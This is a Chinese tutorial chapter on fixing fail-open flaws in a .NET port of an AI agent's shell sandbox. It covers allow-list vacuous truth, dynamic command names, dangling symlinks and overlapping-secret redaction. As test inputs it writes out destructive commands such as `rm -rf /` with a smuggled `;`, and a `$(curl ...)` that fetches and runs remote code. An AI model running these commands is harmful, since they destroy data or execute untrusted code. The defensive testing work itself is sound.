# 第 17.1 篇：修复沙箱里的 fail-open

> 类型：.NET 专属修复（pigo 没有对应提交）
> 修复对象：第 17 篇第 8.2 节复现的 pigo 逻辑问题
> 预计学习时间：2 小时

## 1. 要修什么

第 17 篇忠实移植 pigo 后，复现了这些问题：

| # | 情况 | 修复前 | 修复后 |
|---|------|--------|--------|
| 1 | 允许清单 `["ls"]` + `ls "oops; rm -rf /` | **Allow** | Deny |
| 2 | 允许清单 + `$x -rf /` | **Allow** | Deny |
| 3 | 默认策略 + `x=rm; $x -rf /` | **Allow** | Prompt |
| 4 | 注册 `abcdef123` 和 `123ghi456`，文本 `abcdef123ghi456` | `abcdef[REDACTED:B]` | `[REDACTED:A]` |
| 5 | 悬空的符号链接 | 当作"还不存在的文件" | 当作链接解析 |

前三个都是 **fail-open**：pigo 的代码注释反复强调"绝不 fail-open"，这三条路径却都漏了。第 4 个漏出半个密钥。第 5 个可以写到工作区外。

| 文件 | 修改 |
|------|------|
| `ShellCommands.cs` | 解析结果带上"有没有动态命令名"；动态命令名至少是 Risky |
| `Sandbox.cs` | 允许清单遇到解析失败或动态命令名时拒绝；先判断链接再判断存在 |
| `SandboxGate.cs` | 脱敏改为"在原文上找区间、合并重叠、一次替换" |
| 测试 | 17 个新用例 |

## 2. 先写会失败的测试

```
失敗 AllowListRejectsUnparseable
失敗 AllowListRejectsDynamicNames (3 组)
失敗 DynamicCommandNameIsRisky (4 组)
失敗 OverlappingSecretsAreFullyRedacted
失敗 MarkersAreNotRedactedAgain
失敗 PatternOverlappingARegisteredValue
```

有两个测试在修复前就**通过**了，我逐个查了原因。

**`PatternOverlappingARegisteredValue` 第一版写错了。** 我用 anthropic key `sk-ant-...jkl0` 加上注册值 `jkl0-and-more` 来制造重叠。可 anthropic 的正则 `sk-ant-[A-Za-z0-9_-]{20,}` 是**贪婪**的，`-and-more` 里的字符都在字符集里，整串被一个匹配吞掉了，根本没有重叠。改成 AWS key：它的模式 `AKIA[0-9A-Z]{16}` 正好 20 个字符，会停在中间：

```text
AKIAIOSFODNN7EXAMPLEtail99
└────── AWS 20 ──────┘
             └─ 注册值 EXAMPLEtail99 ─┘
```

改完后测试按预期失败：旧算法先替换较长的 AWS 匹配，`tail99` 留在了明文里。

**`DanglingLinkIsStillALink` 在 Windows 上本来就是对的。** 第 5 节细说。

**测试一定要先看到它失败。** 一个从没失败过的测试，可能根本没在测你以为它在测的东西。

## 3. 允许清单：空集合的陷阱

修复前的代码：

```csharp
var names = ShellCommands.Names(request.Command) ?? [];
...
if (AllowCommands.Count > 0)
{
    return names.All(n => AllowCommands.Contains(n, ...))
        ? SandboxDecision.Allow
        : SandboxDecision.Deny;
}
```

`Names` 解析失败返回 `null`，`?? []` 把它变成空列表。而**空列表的 `All(...)` 永远是 `true`**：没有任何一个元素违反条件。这在逻辑上叫"空真"（vacuous truth）。

Go 版本是同一个问题的另一种写法：`for _, n := range names` 遍历 `nil` 切片执行零次，没有任何一次 `return DecisionDeny`，于是走到最后的 `return DecisionAllow`。

`?? []` 看起来是在"安全地处理 null"，实际上把"不知道有哪些命令"悄悄变成了"没有命令"。**这两者对安全检查的意义完全不同。**

修复：

```csharp
if (AllowCommands.Count > 0)
{
    if (parsed is null || parsed.HasDynamicName)
        return SandboxDecision.Deny;
    return names.All(...) ? SandboxDecision.Allow : SandboxDecision.Deny;
}
```

允许清单的含义是"只能执行这些"。如果我们**看不全**要执行什么，就不能放行。

**通用教训**：写 `All`、`Any`、`foreach` 做安全判断时，问自己一句：集合是空的会怎样？空集合是"确实没有"，还是"我不知道"？

## 4. 动态命令名

### 4.1 问题

```bash
x=rm; $x -rf /
```

第二条命令的第一个词是 `$x`，它的值要到运行时才知道。mvdan 的 `wordLiteral` 对变量返回空串，pigo 就跳过了它：既然没有命令名，自然没有危险命令，结果是 `Safe`。

这违反了 pigo 自己在文件开头写的原则："看不懂的命令绝不默默放行"。解析器其实看得懂语法，只是不知道值；但对安全判断来说，不知道值和看不懂没有区别。

### 4.2 修复

解析器原来只返回命令名列表，现在多返回一个标记：

```csharp
internal sealed record ParsedCommand(IReadOnlyList<string> Names, bool HasDynamicName);
```

在命令位置遇到无法静态确定的词时，设置这个标记：

```csharp
if (word is not null)
{
    ...
    names.Add(NormalizeName(word));
}
else
{
    Dynamic.Value = true;   // a command whose name we cannot know
}
```

分类时，有动态命令名的命令至少是 `Risky`：

```csharp
var worst = parsed.HasDynamicName ? RiskLevel.Risky : RiskLevel.Safe;
```

注意只有**命令位置**上的动态词才算。`echo $HOME`、`cat $(ls)` 里的 `$HOME`、`$(ls)` 是参数，命令名 `echo`、`cat` 是确定的，仍然是 `Safe`。测试 `DynamicArgumentsStaySafe` 守住这一点，避免修过头（每条用到变量的命令都要批准的话，用户很快就会烦到关掉沙箱）。

### 4.3 共享一个标记：StrongBox

`$(...)`、`` `...` ``、`<(...)` 里面的内容由**子解析器**递归解析。`echo $($x y)` 里，动态命令名 `$x` 是子解析器发现的，外层要知道。

一个 `bool` 字段做不到：子解析器是另一个对象，设置的是它自己的字段。所以用一个**共享的盒子**：

```csharp
public StrongBox<bool> Dynamic { get; private init; } = new();
...
new Parser(s, names, depth + 1) { i = i, Dynamic = Dynamic }.ParseNested(this);
```

`StrongBox<T>`（在 `System.Runtime.CompilerServices` 里）就是一个只有一个 `Value` 字段的类。值类型 `bool` 装进引用类型的盒子，多个对象拿着同一个盒子的引用，谁改了大家都看得到。命令名列表 `names` 也是同样的道理：所有子解析器往同一个 `List` 里加。

实验 3 让子解析器各用各的盒子（去掉 `Dynamic = Dynamic`），`echo $($x y)` 和 ``cat <(`which tool` --list)`` 两个用例失败。

## 5. 悬空的链接

### 5.1 问题

修复前，解析链接的代码先问"存在吗"，再问"是链接吗"：

```csharp
FileSystemInfo? info = Directory.Exists(next) ? new DirectoryInfo(next)
    : File.Exists(next) ? new FileInfo(next)
    : null;
if (info is null)
    return ...;   // 当作还不存在
```

在 Linux 上，`File.Exists` 会**跟随**符号链接：链接 `link.txt` 指向 `/outside/new.txt`，而 `/outside/new.txt` 不存在，`File.Exists("link.txt")` 就返回 false。于是 `link.txt` 被当作"工作区里一个还不存在的文件"，判定允许写入。真正写入时，系统跟随链接，在 `/outside` 下创建了文件。

### 5.2 修复

先问"是链接吗"，再问"存在吗"：

```csharp
var probe = new FileInfo(next);
if (probe.LinkTarget is not null)
{
    if (depth >= MaxLinkDepth)
        throw new IOException("too many levels of links");
    var target = probe.ResolveLinkTarget(returnFinalTarget: false)
        ?? throw new IOException("unreadable link");
    current = Resolve(target.FullName, depth + 1);
    continue;
}
if (!Directory.Exists(next) && !File.Exists(next))
    return ...;
```

`LinkTarget` 读的是**链接本身**，目标存不存在都能读出来。

顺带改了两处：

- 用 `returnFinalTarget: false` 一次只解析一层，再递归。这样链条中间某一层悬空时，也能正确拿到目标路径。
- 超过深度上限时，原来的做法是把链接当成普通目录继续走，这本身就是"看不懂就放行"。现在改为抛 `IOException`，调用方会把它变成 `Deny`。

### 5.3 在 Windows 上测不出来

我在测试里建了一个 junction，然后删掉它的目标，得到一个悬空的 junction。结果测试在修复前**就通过了**。

原因：Windows 上 `Directory.Exists` 查询文件属性时，看的是 junction（重解析点）**本身**的属性，不跟随到目标。悬空的 junction 依然"存在"，然后代码读出它的 `LinkTarget`，正确地解析到了工作区外。

所以这个 bug 只在会跟随链接判断存在的系统上出现（Linux 的符号链接）。能真正复现它的测试 `DanglingFileSymlinkIsStillALink` 需要创建文件符号链接，这台机器没有权限，测试会直接返回。

我保留了两个测试：junction 的版本在 Windows 上作为回归保护；符号链接的版本在有权限的环境里（Linux、打开开发人员模式的 Windows）才会真正运行。**这个修复在本机没有被测试验证过**，我是根据 .NET 在 Linux 上的行为推理出来的，这一点要说清楚。

## 6. 脱敏：区间合并

### 6.1 旧算法的问题

```csharp
foreach (var (value, label) in found.OrderByDescending(f => f.Value.Length))
    text = text.Replace(value, $"[REDACTED:{label}]", ...);
```

逐个替换有两个问题。

**问题一：重叠的值只脱敏一半。**

```text
原文：key=abcdef123ghi456
A = abcdef123      （位置 4-13）
B = 123ghi456      （位置 10-19）
```

先替换 B，得到 `key=abcdef[REDACTED:B]`。这时 A 已经不完整地存在于文本里了，替换不到，`abcdef` 留在明文里。

**问题二：替换出来的标记可能被再次替换。** 如果有人注册了一个值恰好是 `REDACTED`（长度 8，满足至少 6 个字符的要求），那么前面替换出来的 `[REDACTED:K]` 里的 `REDACTED` 又会被替换，标记被弄坏。测试 `MarkersAreNotRedactedAgain` 覆盖这种情况。

两个问题的根源一样：**每次替换都在修改后的文本上找下一个值**，而前面的替换已经改变了文本。

### 6.2 新算法

所有匹配都在**原文**上找，记下位置区间：

```csharp
spans.Add(new Span(at, at + value.Length, label, spans.Count));
```

按起点排序，把重叠的区间合并成一段，每段输出一个标记：

```text
原文：  key=abcdef123ghi456 end
A:          [-------]
B:                [-------]
合并：      [-------------]
输出：  key=[REDACTED:A] end
```

```csharp
while (k < spans.Count)
{
    var start = spans[k].Start;
    var end = spans[k].End;
    var best = spans[k];
    for (k++; k < spans.Count && spans[k].Start < end; k++)
    {
        end = Math.Max(end, spans[k].End);
        if (spans[k].Length > best.Length || (spans[k].Length == best.Length && spans[k].Order < best.Order))
            best = spans[k];
    }
    sb.Append(text, copied, start - copied).Append("[REDACTED:").Append(best.Label).Append(']');
    copied = end;
}
```

这是经典的**区间合并**算法：排序后从左到右扫一遍，当前区间和下一个区间重叠（下一个的起点小于当前的终点），就把终点延长。时间复杂度是排序的 O(n log n)。

合并后用哪个标签？用合并段里**最长**的那个匹配的标签；一样长时用**先找到**的（`Order` 小的）。注册值比正则先找，所以注册值优先；正则按列表顺序，所以 `anthropic-key` 优先于 `openai-key`。这保持了第 17 篇所有测试的行为（最长优先、等长时标签更具体）。

只输出一次、只读原文，问题二也就不存在了：标记是**写**到输出里的，不会再被拿去匹配。

`Span` 用的是 `readonly record struct`：一个小的值类型，几个字段加一个计算属性 `Length`，自动获得相等比较和 `ToString`，不会产生堆分配。

### 6.3 相邻的匹配不合并

`spans[k].Start < end` 用的是 `<` 而不是 `<=`：两个值首尾相接（`secret99secret99`）时，它们没有重叠，各自输出一个标记。测试 `EveryOccurrenceAndNeighboursAreRedacted` 期望 `[REDACTED:K][REDACTED:K]`。合并也不会漏掉什么，只是保留"这里有两个密钥"的信息。

## 7. 动手实验

**实验 1：去掉允许清单的检查。** 把 `if (parsed is null || parsed.HasDynamicName)` 改成 `if (false)`：`AllowListRejectsUnparseable` 和 `AllowListRejectsDynamicNames` 的 3 组失败。

**实验 2：不标记动态命令名。** 删掉 `Dynamic.Value = true;`：`DynamicCommandNameIsRisky` 全部 6 组失败，允许清单的两组也跟着失败。

**实验 3：不共享盒子。** 把所有 `, Dynamic = Dynamic }` 改成 ` }`：只有 `echo $($x y)` 和 ``cat <(`which tool` --list)`` 两组失败。其余用例里动态命令名在最外层，不受影响。这说明测试用例要覆盖"嵌套里面"的情况。

**实验 4：旧的脱敏算法。** 用 git 取出第 17 篇的 `SandboxGate.cs`（`git show HEAD~1:src/PiNet.Agent/SandboxGate.cs`），把 `Scrub` 换回去，看哪些测试失败，以及输出里漏出了什么。

**实验 5（思考）：** 动态命令名现在是 `Risky`，需要人工批准。用户看到批准请求 `x=rm; $x -rf /` 时，能看出它要做什么吗？如果命令是 `$(curl -s http://example.com/cmd)` 呢？审批界面应该怎么展示，才能帮用户做出正确的判断？

## 8. 测试

```bash
dotnet test
```

350 个测试全部通过（第 17 篇的 331 个 + 本篇 19 个）。

| 新测试 | 验证什么 |
|--------|---------|
| `AllowListRejectsUnparseable` | 允许清单 + 解析失败 → Deny |
| `AllowListRejectsDynamicNames`（3 组） | 允许清单 + 动态命令名 → Deny |
| `DynamicCommandNameIsRisky`（6 组） | 动态命令名至少 Risky，包括嵌套在 `$()`、`<()` 里的 |
| `DynamicArgumentsStaySafe`（3 组） | 动态参数不影响分类 |
| `DanglingLinkIsStillALink` | 悬空的 junction（Windows 上的回归保护） |
| `DanglingFileSymlinkIsStillALink` | 悬空的文件符号链接（需要符号链接权限） |
| `OverlappingSecretsAreFullyRedacted` | 两个注册值重叠 |
| `PatternOverlappingARegisteredValue` | 正则匹配和注册值重叠 |
| `EveryOccurrenceAndNeighboursAreRedacted` | 每一处都替换，相邻的不合并 |
| `MarkersAreNotRedactedAgain` | 标记不会被再次替换 |

## 9. 自测题

**Q1.** 为什么 `names.All(...)` 会让解析失败的命令通过允许清单？Go 版本是怎么犯同样的错的？

<details><summary>参考答案</summary>

解析失败返回 null，`?? []` 把它变成空列表，空列表的 All 永远返回 true（空真）。Go 里 for 遍历 nil 切片执行零次，没有触发任何 Deny，直接走到最后的 Allow。根本原因是把"不知道有哪些命令"当成了"没有命令"。

</details>

**Q2.** 为什么 `$x -rf /` 要算 Risky，而 `echo $HOME` 仍然是 Safe？

<details><summary>参考答案</summary>

`$x` 在命令位置，要执行什么程序运行时才知道，可能是 rm，看不懂就不能放行。`echo $HOME` 的命令名 echo 是确定的，`$HOME` 只是参数。如果所有用到变量的命令都要批准，沙箱会变得没法用。

</details>

**Q3.** 为什么要用 `StrongBox<bool>`，而不是给 `Parser` 加一个 `bool` 字段？

<details><summary>参考答案</summary>

`$(...)` 等由子解析器（另一个对象）解析，它设置的是自己的字段，外层看不到。StrongBox 是引用类型，父子解析器拿着同一个盒子的引用，任何一个设置了，所有解析器都看得到。

</details>

**Q4.** 旧的脱敏算法有哪两个问题？新算法怎么同时解决它们？

<details><summary>参考答案</summary>

一是重叠的值只脱敏一半：先替换一个值后，另一个值不再完整出现，替换不到，剩下的部分泄露。二是标记可能被再次替换：注册值恰好出现在标记里（如 REDACTED）。两者都是因为在修改后的文本上继续查找。新算法在原文上找出所有匹配的区间，合并重叠的区间，最后一次性输出，标记只写不读。

</details>

**Q5.** 悬空链接的修复为什么在本机测不出来？你怎么看待"没有被测试验证过的修复"？

<details><summary>参考答案</summary>

Windows 上 Directory.Exists 看的是 junction 本身的属性，悬空的 junction 依然"存在"，原代码就能正确处理。bug 只出现在 Linux 这类判断存在时跟随符号链接的系统上，而本机没有创建符号链接的权限。没被验证的修复要如实说明，并留下能在合适环境中运行的测试，而不是声称"已修复并验证"。

</details>

**Q6.** 区间合并时为什么用 `Start < end` 而不是 `<=`？

<details><summary>参考答案</summary>

相邻（首尾相接）的两个匹配并不重叠，各自输出一个标记，不会漏掉任何字符，还保留了"这里有两个密钥"的信息。只有真正重叠时才需要合并。

</details>

## 10. 掌握标准

- [ ] 能解释空真，并在自己写的安全判断里检查空集合的情况
- [ ] 能解释为什么动态命令名要算 Risky，以及为什么只看命令位置
- [ ] 知道 `StrongBox<T>` 的用途
- [ ] 能写出区间合并算法，并解释它为什么比逐个替换安全
- [ ] 知道"测试要先看到失败"，以及测试意外通过时该怎么排查
- [ ] 完成实验 1、3、4
- [ ] 自测题至少答对 5 道

## 11. 还没修的

第 17 篇第 8.3 节的两个问题仍然存在：

- 流式的部分结果（`ToolExecutionUpdateEvent`）不经过脱敏就到了 UI
- 结果的 `Details` 不脱敏

它们需要改执行器（给部分结果也加一个 hook），不属于沙箱本身，留待后续处理。

下一篇（第 18 篇）回到 pigo 主线，对应 `d879f9b`：**两层的 Agent 循环 runLoop**。前面写好的流式响应、工具执行、hook，将在这里第一次被组装成一个完整的 Agent。
